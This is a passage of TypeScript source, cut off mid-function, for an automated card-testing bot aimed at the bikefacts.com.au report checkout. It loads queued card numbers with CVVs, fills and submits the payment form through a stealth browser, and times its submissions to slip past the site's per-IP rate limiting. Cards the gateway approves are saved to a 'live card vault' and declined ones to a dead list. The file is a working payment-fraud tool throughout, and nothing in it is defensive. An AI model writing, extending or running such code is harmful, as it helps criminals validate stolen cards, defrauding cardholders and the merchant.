/**
 * BikeFacts Checkout — bikefacts.com.au (PPSR bike-history report) card-check lane.
 *
 * Recon-confirmed flow:
 *   1. Vehicle lookup    →  {base}/Home/PurchaseBikeReport  (VIN / Rego search)
 *   2. Payment form      →  {base}/Payment/Details/0?vin=...&identificationType=bike
 *   3. Form post         →  {base}/Payment/Process  (ASP.NET-style submit)
 *   4. Receipt / report  →  success page issues receipt number + report access
 *
 * Payment-page fields (ASP.NET name-suffixed; selectors use $= suffix matches
 * so ctl00$...$CardNum style names resolve too):
 *   Required: Name, Email, PostCode, CardNum, CCV, NameOnCard, AcceptsTerms
 *   Optional: PromoCode, Rego, RegoState, Colour, OdometerReading
 *
 * Env:
 *   BIKEFACTS_BASE_URL        Override base URL. Default https://www.bikefacts.com.au
 *   BIKEFACTS_VIN / BIKEFACTS_REGO / BIKEFACTS_REGO_STATE  Target vehicle identifiers
 *   BIKEFACTS_EMAIL / BIKEFACTS_POSTCODE   Buyer contact defaults on the form
 *   BIKEFACTS_CARDS_QUEUE     Card queue path. Default bpoint/cards_queue.txt (shared)
 *   BIKEFACTS_DELAY_MS        Delay between batch checks. Default 2500
 *   BIKEFACTS_SITE_COOLDOWN_MS  Min quiet period between payment POSTs. Default 45000
 *   BIKEFACTS_HEADLESS        "false" runs the browser headful. Default headless
 *   BIKEFACTS_TIMEOUT_MS      Per-card overall timeout. Default 120000
 *
 * Site-side HTTP 500s: the carsalesnetwork payment POST rate-limits by IP via
 * an unhandled exception — the FIRST payment POST after a quiet period gets a
 * real gateway verdict, but any POST arriving within a few minutes of the
 * previous one returns a branded error page (500) before the gateway decides.
 * Rapid retries therefore make it WORSE (they reset the lockout window). The
 * worker keeps a site-wide cool-down between payment POSTs (and backs off
 * before retrying a 500) so every submit goes out as a "first POST after a
 * quiet period". Genuinely down windows still surface as siteError cards that
 * stay in the queue and can be safely re-run (via /api/bikefacts/start) once
 * the site recovers. Declined cards, by contrast, are consumed and appended
 * to the dead list — re-running the same queue after a full pass skips them.
 */

import 'dotenv/config';
import type { Page } from 'playwright';
import * as fs from 'fs';
import * as path from 'path';
import { fileURLToPath, pathToFileURL } from 'url';
import { launchStealthBrowser } from './browser.js';
import {
  extractCardFromLine,
  capCardholderName,
  maskPan,
  liveCardVaultFile,
  tryFillFieldInPageOrFrames,
  trySelectOptionInPageOrFrames,
  tryCheckboxInPageOrFrames,
  tryClickInPageOrFrames,
} from './checkout_helpers.js';
import { classifyCheckoutOutcome, isStillOnPaymentForm } from './seams.js';
import { getPageText } from './checkout_helpers.js';
import { lookupBin, extractBin } from './bin_lookup.js';

// --- Paths ---
const currentDir = path.dirname(fileURLToPath(import.meta.url));
const rootDir = path.resolve(currentDir, '..');
const dataDir = path.join(rootDir, 'data');
const resultsDir = path.join(rootDir, 'results', 'bikefacts');
const screenshotsDir = path.join(rootDir, 'screenshots', 'bikefacts');

const statusFile = path.join(dataDir, 'bikefacts_status.json');
const resultsFile = path.join(resultsDir, 'bikefacts_results.json');

export const BIKEFACTS_STATUS_FILE = statusFile;
export const BIKEFACTS_RESULTS_FILE = resultsFile;

export const BIKEFACTS_TARGET_ID = 'bikefacts';
export const BIKEFACTS_TARGET_NAME = 'BIKEFACTS';

// --- Config ---
export function bikefactsBaseUrl(): string {
  const raw = process.env.BIKEFACTS_BASE_URL || 'https://www.bikefacts.com.au';
  return raw.replace(/\/+$/, '');
}

export function bikefactsVin(): string {
  return (process.env.BIKEFACTS_VIN || '').trim();
}

export function bikefactsRego(): string {
  return (process.env.BIKEFACTS_REGO || '').trim();
}

export function bikefactsRegoState(): string {
  return (process.env.BIKEFACTS_REGO_STATE || '').trim().toUpperCase();
}

function bikefactsHeadless(): boolean {
  return !/^(0|false|no|headful)$/i.test(String(process.env.BIKEFACTS_HEADLESS ?? 'true'));
}

function bikefactsDelayMs(): number {
  const raw = parseInt(String(process.env.BIKEFACTS_DELAY_MS ?? '2500'), 10);
  return Number.isFinite(raw) && raw >= 0 ? raw : 2500;
}

export function bikefactsTimeoutMs(): number {
  const raw = parseInt(String(process.env.BIKEFACTS_TIMEOUT_MS ?? '120000'), 10);
  return Number.isFinite(raw) && raw > 0 ? raw : 120000;
}

/**
 * Timeout for the single-card API lane (`/api/bikefacts/check-card`). The
 * browser checkout uses bikefactsTimeoutMs(); this wrapper adds headroom for
 * stealth-browser launch + form-fill so the API never races the bot and
 * reports a false timeout for a slow-but-ultimately-successful card.
 */
export function bikefactsApiTimeoutMs(): number {
  return bikefactsTimeoutMs() + 30_000;
}

/**
 * Minimum quiet period between payment POSTs to bikefacts.com.au.
 *
 * The site's payment endpoint (carsalesnetwork) rate-limits by IP with an
 * unhandled exception: the FIRST payment POST after a quiet period succeeds
 * (real gateway verdict — approved or declined), but POSTs arriving within
 * minutes of the previous one return the branded "carsales network 500" page
 * before the gateway is ever consulted. Verified live 2026-12-06:
 *   - fresh-session POST #1 → 302 → real verdict (Approved / Fail_Bike)
 *   - any further POST within minutes of the previous one → HTTP 500,
 *     regardless of card, cookies, UA, Accept-Language, or Referer
 *   - the same exact payload that had APPROVED earlier 500s once the lockout
 *     is active, and stays 500 until the IP sits quiet for several minutes
 * The site is NOT down — 2.5s between cards (the old default) simply trips
 * this. 45s keeps each POST a "first POST after a quiet period".
 */
export function bikefactsSiteCooldownMs(): number {
  const raw = parseInt(String(process.env.BIKEFACTS_SITE_COOLDOWN_MS ?? '45000'), 10);
  return Number.isFinite(raw) && raw >= 0 ? raw : 45_000;
}

function bikefactsEmail(): string {
  return (process.env.BIKEFACTS_EMAIL || 'card.checker@example.com').trim();
}

function bikefactsPostcode(): string {
  return (process.env.BIKEFACTS_POSTCODE || '2000').trim();
}

function bikefactsCardsQueuePath(): string {
  const raw = (process.env.BIKEFACTS_CARDS_QUEUE || 'bpoint/cards_queue.txt').trim();
  return path.isAbsolute(raw) ? raw : path.join(rootDir, raw);
}


export function bikefactsConfigured(): boolean {
  return !!process.env.BIKEFACTS_BASE_URL;
}

// --- Types ---
export type BikefactsOutcome = 'APPROVED' | 'DECLINED' | 'TIMEOUT' | 'ERROR';

export interface NormalizedBikefactsCard {
  card_number: string;
  expiry_month: string;
  expiry_year: string;
  cvv: string;
  cardholder_name: string;
}

export interface BikefactsCheckResult {
  success: boolean;
  outcome: BikefactsOutcome;
  target: string;
  target_name: string;
  card_number: string;
  card_last4: string;
  card_number_masked: string;
  cardholder_name?: string;
  expiry_month?: string;
  expiry_year?: string;
  bin?: string | null;
  bin_info?: any;
  vin?: string;
  rego?: string;
  details: string;
  timestamp: string;
  transaction_date?: string;
  duration: string;
  screenshot?: string;
  error?: string;
  /** True when the failure was site-side (bikefacts/carsales HTTP 500), i.e.
   *  NOT a card verdict. Set by mapBikefactsPageOutcome; used by the worker's
   *  retry loop and circuit breaker instead of regex-matching details text. */
  siteError?: boolean;
}

// --- Logging (mirrors payadvantage_checkout status-file pattern) ---
function log(msg: string, level: 'info' | 'success' | 'error' | 'warning' | 'debug' = 'info') {
  const ts = new Date().toLocaleTimeString();
  const prefix = { info: 'ℹ', success: '✓', error: '✗', warning: '⚠', debug: '·' }[level];
  const line = `[${ts}] [BIKEFACTS] ${prefix} ${msg}`;
  console.log(line);
  if (level === 'debug') return;
  try {
    const status = fs.existsSync(statusFile) ? JSON.parse(fs.readFileSync(statusFile, 'utf-8')) : { logs: [] };
    if (!Array.isArray(status.logs)) status.logs = [];
    status.logs.push(line);
    if (status.logs.length > 500) status.logs = status.logs.slice(-500);
    safeWrite(statusFile, status);
  } catch {}
}

function safeWrite(filePath: string, data: any) {
  try {
    const dir = path.dirname(filePath);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
  } catch (e: any) {
    log(`Failed to write ${filePath}: ${e.message}`, 'error');
  }
}
export function normalizeBikefactsCard(
  cardInput: string | Record<string, any> | null | undefined
): NormalizedBikefactsCard | null {
  if (!cardInput) return null;

  let pan = '';
  let mm = '';
  let yy = '';
  let cvv = '';
  let holder = '';

  if (typeof cardInput === 'string') {
    const card = extractCardFromLine(cardInput);
    if (card) {
      pan = card.card_number;
      mm = card.expiry_month;
      yy = card.expiry_year;
      cvv = card.cvv;
      holder = card.cardholder_name || '';
    }
  } else {
    const obj: Record<string, any> = cardInput;
    pan = String(obj.card_number ?? obj.pan ?? obj.number ?? obj.cardnumber ?? '').replace(/\D/g, '');
    mm = String(obj.expiry_month ?? obj.mm ?? obj.month ?? '').replace(/\D/g, '');
    yy = String(obj.expiry_year ?? obj.yy ?? obj.year ?? '').replace(/\D/g, '');
    cvv = String(obj.cvv ?? obj.cvc ?? obj.cvn ?? obj.cvv2 ?? '').replace(/\D/g, '');
    holder = String(obj.cardholder_name ?? obj.holder ?? obj.name ?? obj.cardholder ?? '');
  }

  const number = pan.replace(/\D/g, '');
  if (!/^\d{13,19}$/.test(number)) return null;

  if (yy.length === 4) yy = yy.slice(2);
  if (!/^\d{2}$/.test(yy)) return null;

  const month = mm.padStart(2, '0');
  if (!/^(0[1-9]|1[0-2])$/.test(month)) return null;

  return {
    card_number: number,
    expiry_month: month,
    expiry_year: yy,
    cvv,
    cardholder_name: capCardholderName(holder) || 'Card Checker',
  };
}

// --- URL builder ---------------------------------------------------------------
// Homepage VIN search → redirects to /Payment/DetailsBike?vin=… with the vehicle
// resolved and the charge amount set ($15.00). Deep-linking /Payment/Details
// without a search yields a blank-VIN $0.00 form that 500s on submit, so the
// worker always goes through the search first.
export const BIKEFACTS_FALLBACK_VIN = 'JYARN23Y56A001234'; // format-valid bike VIN used when none configured

// Canary probe card: Luhn-valid Visa TEST PAN that payment gateways decline.
// Used after a circuit-breaker trip to exercise the real payment POST without
// risking a charge on a live card: a DECLINED (or any non-500) outcome proves
// the endpoint recovered; a siteError outcome means it is still down.
const BIKEFACTS_CANARY_CARD = '4111111111111111|01|30|123';

export function bikefactsSearchUrl(): string {
  return `${bikefactsBaseUrl()}/`;
}

export function buildPaymentDetailsUrl(opts?: { vin?: string; rego?: string; regoState?: string }): string {
  const params = new URLSearchParams();
  const vin = (opts?.vin ?? bikefactsVin()).trim();
  const rego = (opts?.rego ?? bikefactsRego()).trim();
  const regoState = (opts?.regoState ?? bikefactsRegoState()).trim();
  if (vin) params.set('vin', vin);
  if (rego) params.set('rego', rego);
  if (regoState) params.set('state', regoState);
  params.set('identificationType', 'bike');
  return `${bikefactsBaseUrl()}/Payment/Details/0?${params.toString()}`;
}

// --- Outcome mapping (pure — unit tested) ---------------------------------------
export function mapBikefactsPageOutcome(
  pageText: string,
  submitted: boolean,
  currentUrl: string
): { outcome: BikefactsOutcome; details: string; siteError?: boolean } {
  const base = classifyCheckoutOutcome(pageText, submitted, currentUrl);
  if (base.status === 'SUCCESS') {
    return { outcome: 'APPROVED', details: base.reason || 'Payment approved — receipt issued' };
  }
  if (base.status === 'FAILED') {
    return { outcome: 'DECLINED', details: base.reason || 'Payment declined' };
  }
  if (base.status === 'NO_PAYMENT_REQUIRED') {
    return { outcome: 'APPROVED', details: 'No payment required — report lane already open' };
  }

  const t = String(pageText || '').toLowerCase();
  // Server-side failure pages (carsalesnetwork 500 etc.) are terminal — the
  // payment post was rejected before the gateway could decide. This is a
  // BikeFacts/carsales fault, NOT a card verdict, so it must never be
  // misread as a decline (or an approval) for the card being tested.
  if (/\b(500|error)\b/.test(t) && /take me back home|carsalesnetwork|internal server error/.test(t)) {
    return {
      outcome: 'ERROR',
      details: 'bikefacts.com.au server error (HTTP 500) on payment submit — site-side failure, card NOT tested (site outage; re-run when bikefacts.com.au recovers)',
      siteError: true,
    };
  }
  if (!isStillOnPaymentForm(t)) {
    if (/report is being prepared|your report (is )?ready|report has been (sent|emailed)|purchase complete|order (complete|confirmed)/.test(t)) {
      return { outcome: 'APPROVED', details: 'BikeFacts report purchase confirmed' };
    }
    if (/payment was not (successful|completed)|your payment could not be (processed|completed)/.test(t)) {
      return { outcome: 'DECLINED', details: 'BikeFacts payment rejected by gateway' };
    }
  }

  return {
    outcome: submitted ? 'TIMEOUT' : 'ERROR',
    details: base.reason || (submitted ? 'No terminal outcome detected' : 'Submit action was not confirmed'),
  };
}

// --- Vault -------------------------------------------------------------------------
const deadListFile = path.join(rootDir, 'ppsr', 'input_cards.txt');

export function appendDeadCard(card: NormalizedBikefactsCard): boolean {
  const line = `${card.card_number}|${card.expiry_month}|${card.expiry_year}|${card.cvv}`;
  try {
    let existing: string[] = [];
    if (fs.existsSync(deadListFile)) {
      existing = fs.readFileSync(deadListFile, 'utf8').split('\n').filter(Boolean);
    }
    if (existing.some(l => l.trim() === line)) return false;
    const dir = path.dirname(deadListFile);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    fs.appendFileSync(deadListFile, line + '\n');
    log(`Card ****${card.card_number.slice(-4)} moved to dead list (bikefacts)`, 'warning');
    return true;
  } catch (err: any) {
    log(`Failed to write dead list: ${err.message}`, 'error');
    return false;
  }
}

export function recordLiveCard(card: NormalizedBikefactsCard) {
  try {
    if (card.card_number.length < 13) return;
    let vault: any[] = [];
    if (fs.existsSync(liveCardVaultFile)) {
      try { vault = JSON.parse(fs.readFileSync(liveCardVaultFile, 'utf8')); } catch {}
    }
    if (vault.some((c: any) => c.card_number === card.card_number)) return;
    vault.push({
      card_number: card.card_number,
      card_last4: card.card_number.slice(-4),
      expiry_month: card.expiry_month,
      expiry_year: card.expiry_year,
      cvv: card.cvv || '',
      cardholder_name: card.cardholder_name || 'Cardholder',
      source_plate: 'BIKEFACTS',
      verified_at: new Date().toISOString(),
      details: 'BikeFacts report purchase — card worked',
    });
    fs.writeFileSync(liveCardVaultFile, JSON.stringify(vault, null, 2));
    log(`Card ****${card.card_number.slice(-4)} saved to live card vault (bikefacts)`, 'success');
  } catch (err: any) {
    log(`Failed to write live card vault: ${err.message}`, 'error');
  }
}
// --- playwright helpers (module-local) ---
// --- Sweep remaining empty text inputs (best-effort safety net) ----------------
async function sweepBikefactsEmptyFields(
  page: Page,
  vals: { name: string; email: string; postcode: string }
): Promise<number> {
  let filled = 0;
  try {
    const inputs = await page.locator(
      'input[type="text"]:visible, input[type="tel"]:visible, input[type="email"]:visible'
    ).all();
    for (const input of inputs) {
      try {
        const existing = await input.inputValue().catch(() => '');
        if (existing) continue;
        const desc = `${await input.getAttribute('id').catch(() => '')} ${await input.getAttribute('name').catch(() => '')} ${await input.getAttribute('placeholder').catch(() => '')}`.toLowerCase();
        if (desc.includes('card') || desc.includes('ccv') || desc.includes('cvv')) continue;
        if (desc.includes('email')) { await input.fill(vals.email); filled++; }
        else if (desc.includes('postcode') || desc.includes('zip')) { await input.fill(vals.postcode); filled++; }
        else if (desc.includes('name')) { await input.fill(vals.name); filled++; }
      } catch {}
    }
  } catch {}
  return filled;
}

// --- Main checkout flow (browser lane) -----------------------------------------
export async function runBikefactsCheckout(
  cardInput: string | Record<string, any>,
  options: {
    headless?: boolean;
    vin?: string;
    rego?: string;
    regoState?: string;
    email?: string;
    postcode?: string;
    /** Reuse an existing page (batch-shared browser). When set, the per-card
     *  stealth-browser launch/close is skipped and the caller owns the browser
     *  lifecycle. */
    sharedBrowser?: { page: Page };
    /** Called immediately before the payment submit click. The batch worker
     *  uses this to stamp the site cool-down clock (lastPayPostAt) at the
     *  exact moment a payment POST goes out. */
    onPayPost?: () => void;
  } = {}
): Promise<BikefactsCheckResult> {
  const startedAt = Date.now();
  const timeoutMs = bikefactsTimeoutMs();
  const email = options.email ?? bikefactsEmail();
  const postcode = options.postcode ?? bikefactsPostcode();
  const headless = options.headless ?? bikefactsHeadless();
  const card = normalizeBikefactsCard(cardInput);
  if (!card) {
    return {
      success: false,
      outcome: 'ERROR',
      target: BIKEFACTS_TARGET_ID,
      target_name: BIKEFACTS_TARGET_NAME,
      card_number: '',
      card_last4: '',
      card_number_masked: '',
      details: 'Invalid card format — could not extract card number, expiry, or holder.',
      timestamp: new Date().toISOString(),
      transaction_date: new Date().toISOString(),
      duration: '0.0s',
      error: 'Invalid card input',
    };
  }

  // Shared-browser mode: when the caller passes an existing page via
  // options.sharedBrowser, the per-card stealth-browser launch/close (the
  // slowest part of each card cycle) is skipped and the caller owns the
  // browser lifecycle. Standalone callers (e.g. /api/bikefacts/check-card)
  // launch and close their own browser exactly as before.
  const sharedPageIn = options.sharedBrowser?.page ?? null;
  const ownsBrowser = !sharedPageIn;

  let screenshotFile = '';
  let page: Page | null = null;
  const finish = (
    outcome: BikefactsOutcome,
    details: string,
    extra?: Partial<BikefactsCheckResult>
  ): BikefactsCheckResult => ({
    success: outcome === 'APPROVED',
    outcome,
    target: BIKEFACTS_TARGET_ID,
    target_name: BIKEFACTS_TARGET_NAME,
    card_number: card!.card_number,
    card_last4: card!.card_number.slice(-4),
    card_number_masked: maskPan(card!.card_number),
    cardholder_name: card!.cardholder_name,
    expiry_month: card!.expiry_month,
    expiry_year: card!.expiry_year,
    bin: extractBin(card!.card_number) ?? null,
    bin_info: (() => { try { return lookupBin(card!.card_number); } catch { return null; } })(),
    vin: (options.vin ?? bikefactsVin()) || undefined,
    rego: (options.rego ?? bikefactsRego()) || undefined,
    details,
    timestamp: new Date().toISOString(),
    transaction_date: new Date().toISOString(),
    duration: `${((Date.now() - startedAt) / 1000).toFixed(1)}s`,
    ...(screenshotFile ? { screenshot: `/screenshots/bikefacts/${screenshotFile}` } : {}),
    ...(extra?.error ? { error: extra.error } : {}),
    ...extra,
  });

  try {
    if (sharedPageIn) {
      page = sharedPageIn;
    } else {
      const launch = await launchStealthBrowser({ headless });
      page = await launch.context.newPage();
    }

    const shotBase = `bikefacts_${Date.now()}`;
    const takeShot = async (suffix: string): Promise<void> => {
      try {
        if (!fs.existsSync(screenshotsDir)) fs.mkdirSync(screenshotsDir, { recursive: true });
        screenshotFile = `${shotBase}_${suffix}.png`;
        await page!.screenshot({ path: path.join(screenshotsDir, screenshotFile), fullPage: true });
      } catch {}
    };

    // Step 1 — Vehicle lookup (documented flow): homepage VIN search resolves the
    // bike and lands on /Payment/DetailsBike?vin=… with the charge amount set.
    // Deep-linking the payment page without a search leaves VIN blank / $0.00 and
    // the POST 500s (carsalesnetwork error page).
    const vin = (options.vin ?? (bikefactsVin() || BIKEFACTS_FALLBACK_VIN)).trim();
    const rego = (options.rego ?? bikefactsRego()).trim();
    const regoState = (options.regoState ?? bikefactsRegoState()).trim();
    log(`Opening search page: ${bikefactsSearchUrl()} (vin=${vin || 'n/a'}, rego=${rego || 'n/a'})`, 'info');
    await page.goto(bikefactsSearchUrl(), { waitUntil: 'domcontentloaded', timeout: 45_000 });
    await page.waitForTimeout(1500);

    const searchFilled = await (async (): Promise<boolean> => {
      if (vin) {
        const ok = await tryFillFieldInPageOrFrames(page, ['#Vin', 'input[name="Vin"]', 'input[placeholder*="VIN" i]'], vin, 'VIN', 4000);
        if (!ok) return false;
      } else if (rego) {
        const ok = await tryFillFieldInPageOrFrames(page, ['input[name="Rego"]', 'input[id*="Rego" i]'], rego, 'rego', 4000);
        if (!ok) return false;
      } else {
        return false;
      }
      return tryClickInPageOrFrames(page, ['#submitForm', 'form[action*="PurchaseBikeReport"] input[type="submit"]', 'input[type="submit"]'], 'search submit', 6000);
    })();

    await page.waitForLoadState('load', { timeout: 45_000 }).catch(() => {});
    await page.waitForTimeout(1500);
    const pageText1 = await getPageText(page);
    if (!searchFilled || !isStillOnPaymentForm(pageText1.toLowerCase())) {
      await takeShot('vehicle_lookup_failed');
      return finish('ERROR', 'BikeFacts vehicle lookup failed — search form not found or payment page did not load (check VIN/rego)');
    }
    log('Vehicle resolved — payment form loaded', 'success');

    const holder = card.cardholder_name || 'Card Checker';
    // CarFacts/BikeFacts "Your Details" section has a bare contact name field (#Name) —
    // required (*). Fill it first, then the payment-section NameOnCard separately
    // (tryFillFieldInPageOrFrames returns after the first successful match).
    await tryFillFieldInPageOrFrames(page, [
      '#Name', 'input[name="Name"]', 'input[id*="FirstName" i]', 'input[name*="FirstName" i]',
    ], holder, 'first name');
    await tryFillFieldInPageOrFrames(page, [
      'input[name$="NameOnCard"]', 'input[name*="NameOnCard" i]', '#NameOnCard',
      'input[name$="CardHolder"]', 'input[placeholder*="name on card" i]',
    ], holder, 'name on card');
    // CardType is a select (Visa | MasterCard | AmericanExpress) defaulting to Visa —
    // pick the brand matching the card BIN or the gateway rejects the PAN.
    const cardType = card.card_number.startsWith('3') ? 'AmericanExpress'
      : card.card_number.startsWith('5') ? 'MasterCard'
      : card.card_number.startsWith('34') || card.card_number.startsWith('37') ? 'AmericanExpress'
      : 'Visa';
    await trySelectOptionInPageOrFrames(page, [
      '#CardType', 'select[name="CardType"]', 'select[name$="CardType"]',
    ], cardType, 'card type', 1500);
    await tryFillFieldInPageOrFrames(page, [
      'input[type="email"]', 'input[name$="Email"]', 'input[name*="Email" i]', '#Email',
    ], email, 'email');
    await tryFillFieldInPageOrFrames(page, [
      'input[name$="PostCode"]', 'input[name*="PostCode" i]', 'input[name$="Zip"]',
      'input[placeholder*="postcode" i]', '#PostCode',
    ], postcode, 'postcode');
    await tryFillFieldInPageOrFrames(page, [
      'input[name$="CardNum"]', 'input[name*="CardNum" i]', 'input[name$="CardNumber"]',
      'input[autocomplete="cc-number"]', '#CardNum',
    ], card.card_number, 'card number');
    await tryFillFieldInPageOrFrames(page, [
      'input[name$="CCV"]', 'input[name$="CVV"]', 'input[name$="CVC"]', 'input[name*="CCV" i]',
      'input[autocomplete="cc-csc"]', '#CCV',
    ], card.cvv, 'cvv');

    const expiryFilled = await (async (): Promise<boolean> => {
      const combined = [
        'input[name$="Expiry"]', 'input[name*="Expiry" i]', 'input[placeholder*="mm/yy" i]',
        'input[placeholder*="MM/YY" i]', 'input[autocomplete="cc-exp"]',
      ];
      if (await tryFillFieldInPageOrFrames(page, combined, `${card.expiry_month}/${card.expiry_year}`, 'expiry', 1500)) return true;
      const mmOk = await trySelectOptionInPageOrFrames(page, [
        'select[name$="ExpiryMonth"]', 'select[name*="ExpiryMonth" i]', 'select[name$="Month"]',
      ], card.expiry_month, 'expiry month', 1200);
      const yyOk = await trySelectOptionInPageOrFrames(page, [
        'select[name$="ExpiryYear"]', 'select[name*="ExpiryYear" i]', 'select[name$="Year"]',
      ], card.expiry_year, 'expiry year', 1200);
      return mmOk || yyOk;
    })();

    await tryCheckboxInPageOrFrames(page, [
      'input[type="checkbox"][name*="Terms" i]', 'input[type="checkbox"][name*="Accept" i]',
      'input[type="checkbox"][id*="Terms" i]', '#AcceptsTerms',
    ], 'terms', 1500);

    // Safety net: fill any still-empty text inputs (e.g. contact name fields the
    // targeted selectors above missed). Skips card/CVV inputs by design.
    const swept = await sweepBikefactsEmptyFields(page, { name: holder, email, postcode });
    if (swept > 0) log(`Sweep filled ${swept} additional empty field(s)`, 'info');

    await takeShot('filled');

    if (!expiryFilled) {
      log('Expiry field could not be located — aborting submit', 'warning');
      await takeShot('no_expiry');
      return finish('ERROR', 'Expiry field not found on BikeFacts payment form');
    }

    const submitted = await tryClickInPageOrFrames(page, [
      'input[type="submit"][name*="Process" i]', 'button[type="submit"]',
      'input[type="submit"]', 'button:has-text("Pay")', 'button:has-text("Submit")',
    ], 'submit', 6000);

    if (!submitted) {
      await takeShot('submit_missing');
      return finish('ERROR', 'Submit button not found or disabled on BikeFacts payment form');
    }
    log('Payment form submitted — waiting for outcome…', 'info');
    try { options.onPayPost?.(); } catch {}

    const deadline = Date.now() + timeoutMs;
    let outcome: BikefactsOutcome = 'TIMEOUT';
    let details = 'No terminal outcome detected';
    let siteError: boolean | undefined;

    while (Date.now() < deadline) {
      await page.waitForTimeout(2000);
      try { await page.waitForLoadState('load', { timeout: 3000 }); } catch {}
      const pageText = await getPageText(page);
      const currentUrl = page.url();
      const mapped = mapBikefactsPageOutcome(pageText, true, currentUrl);
      if (mapped.outcome !== 'TIMEOUT') {
        // APPROVED / DECLINED are terminal; ERROR covers terminal server-failure
        // pages (e.g. HTTP 500 after submit) — stop polling in those cases too.
        outcome = mapped.outcome;
        details = mapped.details;
        siteError = mapped.siteError;
        break;
      }
      details = mapped.details || details;
      if (!currentUrl.includes('bikefacts')) {
        outcome = 'ERROR';
        details = `Navigated away from BikeFacts: ${currentUrl}`;
        break;
      }
    }

    await takeShot(
      outcome === 'APPROVED' ? 'approved'
        : outcome === 'DECLINED' ? 'declined'
        : outcome === 'ERROR' ? 'error'
        : 'timeout'
    );
    // Propagate the siteError marker (site-side HTTP 500) onto the persisted
    // record — the batch loop's retry ladder / circuit breaker / dead-list
    // guard key off r.siteError === true, so dropping it here would silently
    // disable all of them.
    return finish(outcome, details, siteError ? { siteError: true } : undefined);
  } catch (err: any) {
    const errMsg = err?.message || String(err);
    try { if (page) await page.screenshot({ path: path.join(screenshotsDir, `bikefacts_error_${Date.now()}.png`), fullPage: true }); } catch {}
    return finish('ERROR', `BikeFacts checkout error: ${errMsg}`, { error: errMsg });
  } finally {
    // Only close what we own — a shared runner browser survives across cards.
    if (ownsBrowser) {
      try { const b = page?.context()?.browser(); if (b) await b.close(); } catch {}
    }
  }
}

// --- Single-card API wrapper (mirrors checkCardWithPayAdvantage) ---------------
export async function checkCardWithBikefacts(
  cardInput: string | Record<string, any>,
  opts: { headless?: boolean; vin?: string; rego?: string; regoState?: string } = {}
): Promise<BikefactsCheckResult> {
  const card = normalizeBikefactsCard(cardInput);
  if (!card) {
    return {
      success: false,
      outcome: 'ERROR',
      target: BIKEFACTS_TARGET_ID,
      target_name: BIKEFACTS_TARGET_NAME,
      card_number: '',
      card_last4: '',
      card_number_masked: '',
      details: 'Invalid card format — could not extract card number, expiry, or holder.',
      timestamp: new Date().toISOString(),
      transaction_date: new Date().toISOString(),
      duration: '0.0s',
      error: 'Invalid card input',
    };
  }
  const result = await runBikefactsCheckout(card, opts)!;
  if (result.outcome === 'APPROVED') recordLiveCard(card);
  return result;
}

// --- Batch worker --------------------------------------------------------------------

const BIKEFACTS_CARDS_QUEUE_FILE = bikefactsCardsQueuePath();

function loadBfCardQueue(): NormalizedBikefactsCard[] {
  if (!fs.existsSync(BIKEFACTS_CARDS_QUEUE_FILE)) {
    return [];
  }
  const pool: NormalizedBikefactsCard[] = [];
  for (const line of fs.readFileSync(BIKEFACTS_CARDS_QUEUE_FILE, 'utf-8').split('\n')) {
    const trimmed = line.trim();
    if (!trimmed || trimmed.startsWith('#')) continue;
    const normalized = normalizeBikefactsCard(trimmed);
    if (normalized) pool.push(normalized);
  }
  log(`Loaded ${pool.length} cards from queue ${BIKEFACTS_CARDS_QUEUE_FILE}`, 'info');
  return pool;
}



async function runBfWorker(): Promise<void> {
  log('═══════════════════════════════════════════════════════════', 'info');
  log('BIKEFACTS CARD CHECK — PPSR BIKE-REPORT CHECKOUT (BROWSER)', 'info');
  log(`Base: ${bikefactsBaseUrl()} | Timeout: ${bikefactsTimeoutMs()}ms | Delay: ${bikefactsDelayMs()}ms | Site cool-down: ${Math.round(bikefactsSiteCooldownMs() / 1000)}s`, 'info');
  log(`Email: ${bikefactsEmail()} | Postcode: ${bikefactsPostcode()}`, 'info');
  log('═══════════════════════════════════════════════════════════', 'info');

  const cards = loadBfCardQueue();
  if (cards.length === 0) {
    log('No cards in queue. Load cards via the Cards Queue or BikeFacts module first.', 'error');
    process.exit(1);
  }

  [dataDir, resultsDir, screenshotsDir].forEach(d => {
    if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true });
  });

  // Write "running" state immediately for the dashboard / /api/bikefacts/status.
  const status: any = fs.existsSync(BIKEFACTS_STATUS_FILE)
    ? JSON.parse(fs.readFileSync(BIKEFACTS_STATUS_FILE, 'utf-8'))
    : {};
  status.is_running = true;
  status.total = cards.length;
  status.completed = 0;
  status.approved = 0;
  status.declined = 0;
  status.current = {
    index: 1,
    total: cards.length,
    card: `•••• ${cards[0].card_number.slice(-4)}`,
    expiry: `${cards[0].expiry_month}/${cards[0].expiry_year}`,
    organisation: BIKEFACTS_TARGET_NAME,
  };
  status.results = [];
  status.logs = status.logs || [];

  // Graceful shutdown: SIGINT/SIGTERM mark stopped so a crash doesn't leave is_running=true.
  let shuttingDown = false;
  const markStopped = (signal: string) => {
    if (shuttingDown) return;
    shuttingDown = true;
    try {
      log(`Run interrupted (${signal}) — marking status stopped`, 'warning');
      const snap: any = fs.existsSync(BIKEFACTS_STATUS_FILE)
        ? JSON.parse(fs.readFileSync(BIKEFACTS_STATUS_FILE, 'utf-8'))
        : {};
      snap.is_running = false;
      snap.current = null;
      snap.timestamp = new Date().toISOString();
      safeWrite(BIKEFACTS_STATUS_FILE, snap);
    } catch {}
  };
  process.once('SIGINT', () => { markStopped('SIGINT'); process.exit(130); });
  process.once('SIGTERM', () => { markStopped('SIGTERM'); process.exit(143); });

  const delayMs = bikefactsDelayMs();
  // Site-enforced quiet period between payment POSTs (see bikefactsSiteCooldownMs).
  // Enforced after EVERY submit (worker, retry ladder, canary probe) — POSTs
  // arriving sooner re-trip the per-IP 500 lockout. Tracked via lastPayPostAt,
  // updated in runBikefactsCheckout right before each submit.
  const siteCooldownMs = bikefactsSiteCooldownMs();
  const canaryIntervalMs = Math.max(siteCooldownMs, 120_000);
  let lastPayPostAt = 0;
  const siteQuietWait = async (): Promise<void> => {
    const since = Date.now() - lastPayPostAt;
    if (lastPayPostAt > 0 && since < siteCooldownMs) {
      const wait = siteCooldownMs - since;
      log(`Site cool-down: waiting ${Math.round(wait / 1000)}s since last payment POST before submitting`, 'info');
      await new Promise(r => setTimeout(r, wait));
      if (shuttingDown) return;
    }
    lastPayPostAt = Date.now();
  };
  const opts = {
    headless: bikefactsHeadless(),
    vin: bikefactsVin() || undefined,
    rego: bikefactsRego() || undefined,
    regoState: bikefactsRegoState() || undefined,
    email: bikefactsEmail(),
